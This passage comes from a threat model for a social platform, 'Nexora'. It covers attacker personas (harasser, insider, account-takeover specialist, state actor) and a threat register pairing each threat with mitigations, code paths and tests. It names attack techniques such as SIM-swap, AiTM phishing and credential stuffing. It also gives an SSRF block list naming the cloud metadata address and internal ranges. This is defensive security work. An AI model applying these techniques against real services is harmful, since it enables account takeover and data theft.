| ----------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Capability        | A handful of accounts, sock puppets, off-platform coordination, knowledge of the victim                                                                                                                                                                                                                                                                                                 |
| Motivation        | Intimidate, humiliate, or surveil one specific person                                                                                                                                                                                                                                                                                                                                   |
| Skill             | Low technical, high social. Will find every surface the block does not cover                                                                                                                                                                                                                                                                                                            |
| Signals           | Repeat report subject from the same victim, new accounts contacting the same target, mention/tag bursts at one user, block-evasion patterns (new account, same device/IP/behavioural fingerprint contacting the same target within 7 days)                                                                                                                                              |
| Targeted controls | Blocks evaluated first and bidirectionally in every read path; block-evasion detection linking device/registration signals to prior blocks; mention/tag privacy settings; comment controls; DM request folder for non-friends; notification rate limits per (actor → target) pair; "restrict" as a quiet control; one-tap report-and-block; harassment severity fast-lane in moderation |
| Accepted residual | Off-platform harassment and screenshot-based abuse are outside our enforcement surface; we document what we can and cannot do to the victim honestly                                                                                                                                                                                                                                    |

### 5.5 P5 — Insider (staff abuse)

| Field             | Value                                                                                                                                                                                                                                                                                                                                                                                                         |
| ----------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Capability        | Valid staff credentials, knowledge of internal tooling, possibly legitimate case access                                                                                                                                                                                                                                                                                                                       |
| Motivation        | Curiosity about a public figure, stalking a person they know, selling data, aiding an outside party                                                                                                                                                                                                                                                                                                           |
| Skill             | Varies. Most damaging variant is a competent engineer with production access                                                                                                                                                                                                                                                                                                                                  |
| Signals           | Reads without an attached case, access to accounts sharing a surname/geography with the actor, off-hours access spikes, breadth of distinct targets viewed per shift, repeated views of the same non-case target, direct DB queries outside runbooks                                                                                                                                                          |
| Targeted controls | Least-privilege role catalogue (`RBAC_MATRIX.md`); case-bound data access; justification strings on privileged reads; DM exposure narrowed to reported window; immutable audit log written to a separate account with S3 Object Lock; nightly anomaly detection on audit stream; quarterly access review; production DB access only via break-glass with recorded session; sensitive-account watchlist paging |
| Accepted residual | A staff member with legitimate case access can memorise what they see. Deterrence + detection + fast offboarding, not prevention                                                                                                                                                                                                                                                                              |

### 5.6 P6 — Account-takeover specialist

| Field             | Value                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               |
| ----------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Capability        | SIM-swap partners, targeted phishing (reverse-proxy AiTM kits), recovery-flow social engineering, session-cookie stealers via malware                                                                                                                                                                                                                                                                                                                                                                                                               |
| Motivation        | High-value handles, creator monetisation, extortion using private media                                                                                                                                                                                                                                                                                                                                                                                                                                                                             |
| Skill             | High. Attacks the recovery path, not the login path                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |
| Signals           | Recovery initiated from a new device/geo, email/phone change immediately followed by password change, MFA removal attempts, support-channel pressure tactics, session token used from a new ASN within minutes of issuance                                                                                                                                                                                                                                                                                                                          |
| Targeted controls | SMS demoted to last-resort recovery factor and never a sole factor for accounts with a stronger factor enrolled; 24-hour cooling period and dual-channel notification on email/phone change; MFA removal requires the remaining strongest factor plus 48-hour delay with reversible window; refresh-token rotation with reuse detection that kills the whole family; session list with remote revoke; support staff cannot reset MFA (only `TRUST_SAFETY_ADMIN` with `security:mfa:reset` and two-person approval); token binding to device id hash |
| Accepted residual | Malware-stolen live sessions on a user's own machine cannot be fully prevented; detection is via impossible-travel/ASN change heuristics and user-visible session management                                                                                                                                                                                                                                                                                                                                                                        |

### 5.7 P7 — State-level adversary — OUT OF SCOPE (stated)

We do **not** design Nexora to withstand a state-level adversary that can compel our cloud
provider, intercept traffic at the backbone, coerce employees, or deploy implants in the supply
chain. This is an explicit, documented limitation, not an oversight.

What this means concretely:

- Because there is **no end-to-end encryption**, a party with lawful or unlawful access to our
  database can read message content. We must never imply otherwise in product copy.
- Our controls against this persona are limited to: minimising retention, encrypting at rest and
  in transit, restricting who can read what, logging every access immutably, and handling legal
  process through a documented review path with counsel.
- If a market requires resistance to this persona, the answer is a product change (E2EE, data
  residency, or non-availability in that market), not a configuration change. See
  `PRIVACY_MODEL.md#messaging` for the E2EE prerequisite list.

---

## 6. Top 25 threats

Likelihood and Impact: `L` / `M` / `H`. Ordered by risk, then by boundary.
"Where implemented" paths are the authoritative owners of the mitigation.
"Verification" names the test that must exist and must fail if the mitigation is removed.

| ID   | Threat                                                                                                    | Boundary    | Likelihood | Impact | Mitigation                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | Where implemented                                                                                                                                                                                                                                                | Verification                                                                                                                                                                                         |
| ---- | --------------------------------------------------------------------------------------------------------- | ----------- | ---------- | ------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| T-01 | Credential stuffing against `POST /api/v1/auth/login` yields working sessions                             | B2          | H          | H      | Argon2id (19 456 KiB / t=2 / p=1); per-account bucket 5 fails/15 min then exponential lock to 15 min; per-IP bucket 20 fails/10 min; per-ASN velocity rule at edge; breached-password check on signup + change; uniform `INVALID_CREDENTIALS` response and constant-work path for unknown users; new-device notification                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | `backend/api/src/main/java/com/nexora/auth/domain/LoginAttemptPolicy.java`, `.../auth/domain/PasswordHasher.java`, `.../auth/infrastructure/BreachedPasswordClient.java`, `backend/platform/src/main/java/com/nexora/platform/ratelimit/TokenBucketLimiter.java` | `backend/api/src/test/java/com/nexora/auth/LoginThrottlePolicyTest.java`, `.../auth/LoginResponseUniformityTest.java`                                                                                |
| T-02 | Password-reset token guessed, reused, or valid after use; reset link leaks via referrer                   | B2          | M          | H      | 256-bit random token, stored only as SHA-256 hash, single-use, 30-minute TTL, invalidated on any credential change; reset consumes all sessions; `Referrer-Policy: no-referrer` on reset pages; reset request response is identical for known and unknown addresses                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | `.../auth/domain/PasswordResetService.java`, `apps/web/src/app/(auth)/reset/[token]/page.tsx`                                                                                                                                                                    | `backend/api/src/test/java/com/nexora/auth/PasswordResetTokenTest.java`                                                                                                                              |
| T-03 | Stolen refresh token replayed for long-lived access                                                       | B2          | M          | H      | Refresh rotation: each use issues a new token and marks the old one used; reuse outside the 10 s leeway (`NEXORA_REFRESH_TOKEN_REUSE_LEEWAY`) revokes the entire token family and forces re-auth; tokens hashed at rest; bound to `X-Nexora-Device-Id` hash; revocation set in Redis checked by API and realtime                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | `.../auth/domain/RefreshTokenRotationService.java`, `.../auth/infrastructure/RevokedTokenCache.java`                                                                                                                                                             | `backend/api/src/test/java/com/nexora/auth/RefreshTokenReuseDetectionTest.java`                                                                                                                      |
| T-04 | MFA bypassed on the staff plane (unenrolled staff, TOTP replay, recovery-code abuse)                      | B6          | M          | H      | Staff login is rejected without an enrolled second factor (`MFA_REQUIRED`); TOTP codes single-use within their window via Redis nonce; 10 recovery codes, hashed, single-use, regeneration audited; WebAuthn required for `TRUST_SAFETY_ADMIN`/`ADMIN`/`SUPER_ADMIN`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                | `.../auth/domain/StaffAuthenticationPolicy.java`, `.../auth/domain/TotpVerifier.java`                                                                                                                                                                            | `backend/api/src/test/java/com/nexora/auth/StaffMfaEnforcementTest.java`                                                                                                                             |
| T-05 | Privilege escalation by sending `role`/`permissions`/`isStaff` in a profile or signup payload             | B2          | M          | H      | Request records contain no role field; unknown JSON properties rejected; principal roles loaded from DB per request; role changes only through `admin:role:grant`; ArchUnit rule forbids `role`, `roles`, `permissions`, `isStaff`, `strikeCount` as fields on any `*Request` type                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | `backend/platform/src/main/java/com/nexora/platform/security/PrincipalLoader.java`, `.../platform/web/JacksonStrictConfig.java`, `.../admin/domain/RoleGrantService.java`                                                                                        | `backend/api/src/test/java/com/nexora/platform/architecture/NoRoleInRequestPayloadArchTest.java`, `.../users/ProfileUpdateIgnoresRoleTest.java`                                                      |
| T-06 | IDOR: `GET /api/v1/posts/{postId}` returns a post the caller may not see                                  | B2          | H          | H      | Every read passes `PrivacyDecisionService.canView(viewer, post)`; UUIDv7 ids are unguessable but never relied on for authorization; denial returns `404 POST_NOT_FOUND` to avoid existence leak                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     | `backend/api/src/main/java/com/nexora/privacy/api/PrivacyDecisionService.java`, `.../posts/domain/PostReadService.java`, `.../posts/web/PostController.java`                                                                                                     | `backend/api/src/test/java/com/nexora/posts/PostVisibilityAuthorizationTest.java` (matrix over all 6 audience values × viewer relationships)                                                         |
| T-07 | IDOR: reading another user's conversation or messages by id                                               | B2/B3       | M          | H      | `IsConversationMember` guard on every messaging endpoint and on WS `conversation:*` subscription; membership resolved from `messaging_participant`, never from the request; `404 CONVERSATION_NOT_FOUND` on failure                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | `.../messaging/domain/ConversationAccessGuard.java`, `.../messaging/web/ConversationController.java`, `backend/realtime/src/main/java/com/nexora/platform/security/ws/ChannelSubscriptionGuard.java`                                                             | `backend/api/src/test/java/com/nexora/messaging/ConversationMembershipAuthorizationTest.java`, `backend/realtime/src/test/java/com/nexora/realtime/ChannelSubscriptionGuardTest.java`                |
| T-08 | Media object keys guessed or enumerated in S3 / CDN                                                       | B5          | M          | H      | Object keys are `{ownerIdUuid7}/{mediaIdUuid7}/{variant}.{ext}` with 122 bits of entropy per id; Block Public Access on; bucket policy denies unsigned `GetObject`; no directory listing; CDN origin access control only                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | `.../media/domain/MediaKeyFactory.java`, `infrastructure/terraform/modules/storage/main.tf`                                                                                                                                                                      | `backend/api/src/test/java/com/nexora/media/MediaKeyEntropyTest.java`, `infrastructure/terraform/tests/storage_public_access_test.go`                                                                |
| T-09 | Signed read URL forwarded to third parties, or issued with an over-long TTL                               | B1/B2       | H          | M      | Signed URL TTL is 15 minutes maximum (`NEXORA_SIGNED_UPLOAD_TTL` bounds uploads; reads use `PT5M` for private media, `PT60M` only for `PUBLIC` media); signature scoped to a single object key; authorization is re-evaluated at issue time, so a revoked viewer cannot refresh; URLs are never logged                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | `.../media/domain/SignedUrlIssuer.java`, `.../media/api/MediaAccessService.java`                                                                                                                                                                                 | `backend/api/src/test/java/com/nexora/media/SignedUrlTtlAndScopeTest.java`, `.../platform/logging/RedactorTest.java`                                                                                 |
| T-10 | Signed upload URL abused to store arbitrary/illegal content or overwrite others' objects                  | B2/B5       | M          | H      | Presign is per-object with a server-generated key under the caller's own prefix, `Content-Type` and `Content-Length` conditions pinned, single PUT, 15-minute TTL; uploads land in `nexora-uploads` (no public read, no CDN) and only move to `nexora-media` after the media worker validates magic bytes, dimensions, and malware scan; orphan uploads deleted after 24 h                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | `.../media/domain/UploadTicketService.java`, `backend/workers/src/main/java/com/nexora/media/worker/MediaValidationWorker.java`                                                                                                                                  | `backend/api/src/test/java/com/nexora/media/UploadTicketConditionsTest.java`, `backend/workers/src/test/java/com/nexora/media/MagicByteValidationTest.java`                                          |
| T-11 | SSRF via link unfurling reaches instance metadata or internal services                                    | B4          | M          | H      | DNS-resolution allowlist check (public unicast only) before connect and after each redirect, max 3 redirects, no `file:`/`gopher:`/`ftp:` schemes, 5 s connect + 5 s read timeout, 512 KiB cap, dedicated egress subnet, IMDSv2 with hop limit 1, response parsed as HTML only and never echoed verbatim                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | `backend/workers/src/main/java/com/nexora/posts/worker/LinkUnfurlWorker.java`, `backend/platform/src/main/java/com/nexora/platform/http/SafeHttpClient.java`                                                                                                     | `backend/platform/src/test/java/com/nexora/platform/http/SafeHttpClientSsrfTest.java` (asserts blocks for 127.0.0.1, 169.254.169.254, 10/8, ::1, redirect-to-internal, DNS rebinding double-resolve) |
| T-12 | Stored XSS via post body, bio, community description, or display name                                     | B2/client   | M          | H      | Server stores raw text and never HTML; all rendering is React text interpolation (no `dangerouslySetInnerHTML` — ESLint error); rich entities (mentions, hashtags, links) are transported as structured offsets, not markup; link entities rendered with `rel="nofollow ugc noopener noreferrer"` and scheme allowlist `http                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | https                                                                                                                                                                                                                                                            | mailto`; CSP `default-src 'self'; script-src 'self' 'nonce-{n}'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'`                                                                         | `.../posts/domain/ContentEntityExtractor.java`, `apps/web/src/components/content/RichText.tsx`, `apps/web/next.config.ts` (CSP headers) | `apps/web/tests/security/xss-payloads.spec.ts` (20 payload corpus across post/bio/community fields), `apps/web/.eslintrc` rule test |
| T-13 | CSRF against the cookie-authenticated web and admin sessions                                              | B2          | M          | H      | `SameSite=Lax` on web and `Strict` on admin; double-submit CSRF token required on every state-changing BFF route, compared with constant-time equality; `Origin`/`Sec-Fetch-Site` validation server-side; API accepts cookie auth **only** from the BFF (bearer-only for direct calls); no state change on `GET`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | `apps/web/src/lib/session/csrf.ts`, `apps/admin/src/lib/session/csrf.ts`, `backend/platform/src/main/java/com/nexora/platform/security/OriginValidationFilter.java`                                                                                              | `apps/web/tests/security/csrf.spec.ts`, `backend/api/src/test/java/com/nexora/platform/security/OriginValidationFilterTest.java`                                                                     |
| T-14 | Mass account creation by a bot farm                                                                       | B2          | H          | M      | Signup requires email or phone verification before any reach-granting action; per-IP 3 signups/hour and per-/24 10/hour; device-id + IP + email-domain clustering with a shared bucket; disposable-domain and VoIP-number deny-lists; proof-of-work challenge on burst detection, escalating to CAPTCHA; new accounts start at trust level `T0` (see §7.1); registration cluster is retained so enforcement can act on the cluster, not one account                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | `.../identity/domain/SignupRiskPolicy.java`, `.../identity/domain/RegistrationClusterService.java`, `backend/platform/src/main/java/com/nexora/platform/ratelimit/CompositeKeyLimiter.java`                                                                      | `backend/api/src/test/java/com/nexora/identity/SignupRiskPolicyTest.java`, `.../identity/RegistrationClusterTest.java`                                                                               |
| T-15 | Bulk scraping through cursor pagination on profiles, followers, and feeds                                 | B2          | H          | M      | Cursors are HMAC-signed and bound to `{principalId, endpoint, filterHash}` — a cursor cannot be replayed by another identity or another endpoint; `limit` ≤ 50; per-identity daily read budget per endpoint class (profiles 5 000, follower lists 2 000, post lists 10 000) enforced in Redis with a 24 h sliding window; follower/following lists honour `privacy.friends_list.visibility` and `privacy.following_list.visibility`; graph-traversal detector flags breadth-first patterns; `429 RATE_LIMITED` with `Retry-After`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   | `backend/platform/src/main/java/com/nexora/platform/pagination/SignedCursor.java`, `.../platform/ratelimit/ReadBudgetLimiter.java`, `.../security/domain/ScrapingDetector.java`                                                                                  | `backend/api/src/test/java/com/nexora/platform/pagination/SignedCursorBindingTest.java`, `.../security/ReadBudgetLimiterTest.java`, `.../security/ScrapingDetectorTest.java`                         |
| T-16 | Account enumeration via username/email/phone lookup, signup, and reset flows                              | B2          | H          | M      | Username availability endpoint is authenticated, rate-limited to 30/hour, and returns only `{available: boolean}`; email/phone lookup ("find friends") accepts only _hashed_ contacts, requires verified contact ownership, caps at 100 per call and 1 000/day, and returns matches only where `privacy.email_discoverability`/`privacy.phone_discoverability` permits; signup with an existing email returns the same `202` as a new signup and sends an "account already exists" email instead; login and reset responses are uniform; timing equalised with a fixed floor                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | `.../identity/web/ContactDiscoveryController.java`, `.../identity/domain/ContactHashMatcher.java`, `.../auth/domain/UniformResponseDelay.java`                                                                                                                   | `backend/api/src/test/java/com/nexora/identity/ContactDiscoveryPrivacyTest.java`, `.../auth/EnumerationResistanceTest.java` (asserts identical body, status, and p95 timing within 20 ms)            |
| T-17 | DM spam and unsolicited-message harassment at volume                                                      | B2/B3       | H          | M      | Non-friend messages land in a **request folder** with no notification until accepted (`privacy.messages.request_folder_enabled`); `privacy.messages.who_can_message` gate; per-sender caps: 20 new conversations/day at `T0`, 50 at `T1`, 200 at `T2`; per-(sender→recipient) cap of 5 unanswered messages; duplicate-body detector across recipients (SimHash ≤ 3 ⇒ throttle then queue for review); link-in-first-message to a low-reputation domain blocks send with `MESSAGE_BLOCKED_LINK_POLICY`; recipient-side one-tap report-and-block                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | `.../messaging/domain/MessageSendPolicy.java`, `.../messaging/domain/DuplicateMessageDetector.java`, `.../privacy/api/PrivacyDecisionService.java`                                                                                                               | `backend/api/src/test/java/com/nexora/messaging/MessageSendPolicyTest.java`, `.../messaging/DuplicateMessageDetectorTest.java`                                                                       |
| T-18 | Follow spam / mass follow-unfollow churn                                                                  | B2          | H          | M      | Per-account follow budget scaled by trust level (`T0` 30/day, `T1` 150/day, `T2` 500/day) and hourly burst cap of 20; unreciprocated-ratio brake: when `following / max(followers,1) > 5` and `following > 500`, the daily budget halves; follow-unfollow of the same target more than twice in 7 days is rejected with `FOLLOW_CHURN_BLOCKED`; blocked and previously-reported targets are excluded from recommendations                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | `.../socialgraph/domain/FollowRatePolicy.java`, `.../socialgraph/domain/FollowChurnDetector.java`                                                                                                                                                                | `backend/api/src/test/java/com/nexora/socialgraph/FollowRatePolicyTest.java`, `.../socialgraph/FollowChurnDetectorTest.java`                                                                         |
| T-19 | Notification-based harassment: mention/tag/reaction bombing of one victim                                 | B2/B4       | M          | M      | `privacy.mentions.who_can_mention` and `privacy.tags.who_can_tag` gates evaluated at write time; tag requires approval when `privacy.tags.review_required = true`; per-(actor→target) notification cap of 5 per hour and 15 per day, then notifications are silently dropped for that pair (content still exists, victim is not pinged); aggregation collapses N reactions into one notification; blocked/muted actors produce no notification; burst from ≥3 new accounts at one target within 1 h opens a `HARASSMENT_BRIGADING` case                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             | `.../notifications/domain/NotificationRatePolicy.java`, `.../notifications/domain/NotificationAggregator.java`, `.../moderation/domain/BrigadingDetector.java`                                                                                                   | `backend/api/src/test/java/com/nexora/notifications/NotificationRatePolicyTest.java`, `.../moderation/BrigadingDetectorTest.java`                                                                    |
| T-20 | ReDoS through user-controlled input hitting a backtracking regex                                          | B2/B4       | M          | M      | No backtracking regex may be applied to user input: mention/hashtag/URL extraction uses a hand-written linear scanner; the only permitted regex on user input are anchored character-class patterns with bounded quantifiers (handle, email shape); a Semgrep rule blocks `Pattern.compile` on non-constant input and blocks nested quantifiers; all regex evaluation on user input runs with a 100 ms watchdog on a virtual thread and returns `VALIDATION_FAILED` on timeout                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | `.../posts/domain/ContentEntityExtractor.java`, `backend/platform/src/main/java/com/nexora/platform/text/LinearScanner.java`, `backend/platform/src/main/java/com/nexora/platform/text/BoundedRegex.java`, `.semgrep/nexora-regex.yml`                           | `backend/platform/src/test/java/com/nexora/platform/text/ContentEntityExtractorFuzzTest.java` (jqwik property test, 10 000 cases, asserts p99 < 5 ms on 10 KiB adversarial inputs)                   |
| T-21 | Decompression / pixel bomb (zip bomb, 64 000×64 000 PNG, huge APNG/GIF, matryoshka MP4) exhausts a worker | B4          | M          | M      | Pre-decode header inspection: reject if `width × height > 50 MP`, if declared frames > 300, or if any dimension > 12 000; byte caps from `NEXORA_MEDIA_MAX_IMAGE_BYTES` / `NEXORA_MEDIA_MAX_VIDEO_BYTES`; `ffprobe` before `ffmpeg`, duration capped by `NEXORA_MEDIA_MAX_VIDEO_SECONDS`; no archive format is accepted anywhere in the product (magic-byte deny-list for zip/gzip/rar/7z even under an image extension); decode runs in a container with 1 GiB memory limit, 2 CPU, no network, read-only root, and a 120 s SIGKILL                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                | `backend/workers/src/main/java/com/nexora/media/worker/MediaValidationWorker.java`, `.../media/worker/ImageBombGuard.java`, `infrastructure/docker/media-worker.Dockerfile`                                                                                      | `backend/workers/src/test/java/com/nexora/media/ImageBombGuardTest.java` (fixture corpus: 10 GiB-expanding PNG, GIF with 5 000 frames, zip renamed `.jpg`, polyglot JPEG/HTML)                       |
| T-22 | Insider reads private user data (DMs, PII) without a legitimate case                                      | B6          | M          | H      | Case-bound access: `moderation:message:read:case` is the only path to message content and requires an open case created from a participant report on that conversation, restricted to the reported window; step-up re-auth within 15 minutes; justification string mandatory; every read audited with the exact fields touched; sensitive-account watchlist pages Security in real time; nightly anomaly job on `security_audit_event`; quarterly access review                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     | `.../moderation/domain/CaseBoundDataAccessService.java`, `.../security/domain/StaffAccessAnomalyDetector.java`, `.../security/api/AuditEventWriter.java`                                                                                                         | `backend/api/src/test/java/com/nexora/moderation/CaseBoundMessageAccessTest.java`, `.../security/AuditCoverageForPrivilegedReadsTest.java`                                                           |
| T-23 | Audit log tampered with or deleted to cover an action                                                     | B5/B6       | L          | H      | Four layers were designed; **two are live.** Live: (1) the grant layer — the application's login (`nexora_api`, member of `nexora_app`, owner of nothing) holds `INSERT`/`SELECT` only on the table and every partition, and cannot drop a partition either (`nexora_drop_month_partition` refuses append-only tables) — in force wherever the non-owner login is configured, reported at startup and by `nexora_db_app_role_privileged` (V1050, `DatabaseRoleCheck`); (2) a `BEFORE UPDATE OR DELETE` trigger on `security_audit_event` that raises for every role including the owner, verified by attempting both mutations in a rolled-back transaction. Not yet live: (b) the per-shard `prevHash`/`rowHash` chain — the columns exist and are `NOT NULL`, but nothing computes or verifies them yet; (c) the hourly shipper to a separate AWS account's Object Lock bucket, and the daily chain verifier. Until (b) and (c) ship, a sufficiently privileged operator with direct database access — the owner (migration) credential, which the JVM tasks still receive for Flyway (`DATABASE_ACCESS.md` §2.5) — can drop the trigger and rewrite history undetected; the application's own login cannot. Tracked in `TODO.md` | `database/migrations/V1008__moderation_and_security.sql` (trigger, live), `V1050__app_role_grants_and_ddl_definers.sql` (grants, live), `scripts/verify-schema.sh` (verifies the trigger)                                                                        | `scripts/verify-schema.sh` asserts UPDATE and DELETE both fail                                                                                                                                       |
| T-24 | Secret leakage through logs, error bodies, or a committed `.env`                                          | B2/B4/build | M          | H      | `.gitignore` blocks `.env`, `.env.*` (except `.env.example`), `*.pem`, `*.p8`, `*.p12`, keystores, `secrets/`; gitleaks runs pre-commit and in CI on the full history; error envelopes never include internals (canonical §7); `Redactor` masks a field deny-list in every log appender; `toString()` on secret-holding types is overridden to `"***"`; ArchUnit forbids `System.out`/`printStackTrace`; CloudWatch subscription filter alerts on patterns resembling keys                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | `.gitignore`, `.github/workflows/security.yml`, `backend/platform/src/main/java/com/nexora/platform/logging/Redactor.java`, `.../platform/config/SecretString.java`                                                                                              | `backend/platform/src/test/java/com/nexora/platform/logging/RedactorTest.java`, `backend/platform/src/test/java/com/nexora/platform/architecture/NoConsoleOutputArchTest.java`, CI job `secret-scan` |
| T-25 | Supply-chain compromise: malicious npm/Maven dependency or poisoned CI action                             | build       | M          | H      | Lockfiles committed and required (`pnpm-lock.yaml`, `mvnw` + `dependency:go-offline` reproducibility); dependency review on every PR; `pnpm` `minimumReleaseAge` gate of 3 days on new versions; GitHub Actions pinned to full commit SHAs; workflow permissions default `contents: read`; OIDC-only cloud auth (no long-lived deploy keys); SBOM (CycloneDX) generated and stored per build; base images pinned by digest and rebuilt weekly; Trivy blocks HIGH/CRITICAL on release builds                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         | `.github/workflows/ci.yml`, `.github/workflows/security.yml`, `package.json` (`packageManager` pin), `infrastructure/docker/*.Dockerfile`                                                                                                                        | CI jobs `dependency-review`, `sbom`, `container-scan`; `scripts/verify.sh` asserts all workflow `uses:` are SHA-pinned                                                                               |

### 6.1 Also tracked (below the top 25, still owned)

| ID   | Threat                                                                                                                                                                              | Boundary | Mitigation                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | Verification                                                                                                            |
| ---- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------- |
| T-26 | SQL injection via search sort/filter parameters                                                                                                                                     | B2       | Enum allowlist for sort keys; parameterized FTS queries with `websearch_to_tsquery`; Semgrep `nexora-no-sql-concat`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | `backend/api/src/test/java/com/nexora/search/SearchInjectionTest.java`                                                  |
| T-27 | WebSocket subscription authorization bypass                                                                                                                                         | B3       | `ChannelSubscriptionGuard` pattern→guard map, deny by default for unknown channel patterns                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | `backend/realtime/src/test/java/com/nexora/realtime/UnknownChannelDeniedTest.java`                                      |
| T-28 | Feed cache poisoning via Redis key collision between viewers                                                                                                                        | B5       | Cache keys namespaced `nexora:v1:feed:{viewerId}:{cursorHash}`; viewer id always in the key; visibility re-checked on hydrate                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | `backend/api/src/test/java/com/nexora/feed/FeedCacheKeyIsolationTest.java`                                              |
| T-29 | Open redirect on OAuth callback / post-login `next` parameter                                                                                                                       | B2       | `next` must be a same-origin relative path matching `^/[A-Za-z0-9/_-]*$`; absolute URLs rejected                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | `apps/web/tests/security/open-redirect.spec.ts`                                                                         |
| T-30 | Unicode homoglyph impersonation in handles and display names                                                                                                                        | B2       | Handles restricted to `[a-z0-9_.]` (canonical §1); display names NFKC-normalised, confusable-skeleton computed and compared against verified/high-follower accounts, mixed-script names flagged to moderation                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | `backend/api/src/test/java/com/nexora/profiles/HomoglyphImpersonationTest.java`                                         |
| T-31 | EXIF GPS in uploaded images deanonymises the uploader's home                                                                                                                        | B4       | All metadata stripped on ingest except orientation; original is deleted after variants are produced                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | `backend/workers/src/test/java/com/nexora/media/ExifStrippingTest.java`                                                 |
| T-32 | Notification/email content leaks private data to a wrong or stale address                                                                                                           | B4       | Notification rendering re-evaluates visibility at send time; email sends re-verify the address is still verified and owned; no message body in push payloads by default (`notification_preview` setting)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | `backend/workers/src/test/java/com/nexora/notifications/PreviewPrivacyTest.java`                                        |
| T-33 | Idempotency-key collision lets one user replay another user's write                                                                                                                 | B2       | Idempotency records keyed `{actorId, route, key}` with a stored request fingerprint; mismatched fingerprint returns `IDEMPOTENCY_KEY_REUSED`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | `backend/api/src/test/java/com/nexora/platform/idempotency/IdempotencyScopeTest.java`                                   |
